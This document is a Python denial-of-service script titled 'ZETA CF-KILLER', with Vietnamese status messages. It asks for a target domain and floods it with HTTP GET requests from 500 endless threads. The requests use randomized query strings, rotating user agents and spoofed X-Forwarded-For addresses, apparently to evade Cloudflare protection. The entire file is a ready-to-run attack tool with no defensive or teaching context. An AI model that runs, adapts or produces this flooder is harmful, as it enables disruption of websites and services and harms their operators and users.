#!/usr/bin/env python3

import socket
import threading
import random
import time
import ssl
from concurrent.futures import ThreadPoolExecutor

print("""
███████╗███████╗████████╗ █████╗     ██████╗ ██████╗  ██████╗ ███████╗
╚══███╔╝██╔════╝╚══██╔══╝██╔══██╗    ██╔══██╗██╔══██╗██╔═══██╗██╔════╝
  ███╔╝ █████╗     ██║   ███████║    ██║  ██║██║  ██║██║   ██║███████╗
 ███╔╝  ██╔══╝     ██║   ██╔══██║    ██║  ██║██║  ██║██║   ██║╚════██║
███████╗███████╗   ██║   ██║  ██║    ██████╔╝██████╔╝╚██████╔╝███████║
╚══════╝╚══════╝   ╚═╝   ╚═╝  ╚═╝    ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝

     ██████╗███████╗    ██╗  ██╗██╗██╗     ██╗     ███████╗██████╗ 
    ██╔════╝██╔════╝    ██║ ██╔╝██║██║     ██║     ██╔════╝██╔══██╗
    ██║     █████╗      █████╔╝ ██║██║     ██║     █████╗  ██████╔╝
    ██║     ██╔══╝      ██╔═██╗ ██║██║     ██║     ██╔══╝  ██╔══██╗
    ╚██████╗██║         ██║  ██╗██║███████╗███████╗███████╗██║  ██║
     ╚═════╝╚═╝         ╚═╝  ╚═╝╚═╝╚══════╝╚══════╝╚══════╝╚═╝  ╚═╝
========================================================================
  ZETA CF-KILLER v7.0  |  🎯 30K REQ SAU 1 PHÚT 🎯  |  By Alpha
========================================================================
""")

target = input("[ZETA] Domain: ").strip()
port = int(input("[ZETA] Port (80/443): ") or 443)
use_ssl = port == 443

uas = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15"
]

START_THREADS = 500
sent = 0
lock = threading.Lock()

def cf_killer():
    global sent
    while True:
        try:
            s = socket.socket()
            s.settimeout(2)
            
            if use_ssl:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=target)
            
            s.connect((target, port))
            
            fake_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            
            payload = f"GET /?{random.randint(1,999999)} HTTP/1.1\r\n"
            payload += f"Host: {target}\r\n"
            payload += f"User-Agent: {random.choice(uas)}\r\n"
            payload += f"X-Forwarded-For: {fake_ip}\r\n"
            payload += f"Connection: keep-alive\r\n\r\n"
            
            s.send(payload.encode())
            s.close()
            
            with lock:
                sent += 1
        except:
            pass

def show_stats():
    last = 0
    start_time = time.time()
    while True:
        time.sleep(1)
        with lock:
            rps = sent - last
            last = sent
            elapsed = int(time.time() - start_time)
            print(f"[ZETA] ⏱ {elapsed}s | Req: {sent} | RPS: {rps} | 🎯 30k/60s")

print(f"\n[ZETA] MUC TIEU: {target}:{port}")
print(f"[ZETA] LUONG: {START_THREADS}")
print(f"[ZETA] 🎯 30K REQUESTS SAU 60 GIÂY 🎯")
print(f"[ZETA] DANG TAN CONG...\n")

executor = ThreadPoolExecutor(max_workers=10000)

for _ in range(START_THREADS):
    executor.submit(cf_killer)

threading.Thread(target=show_stats, daemon=True).start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    print(f"\n[ZETA] DUNG! Tong: {sent} requests")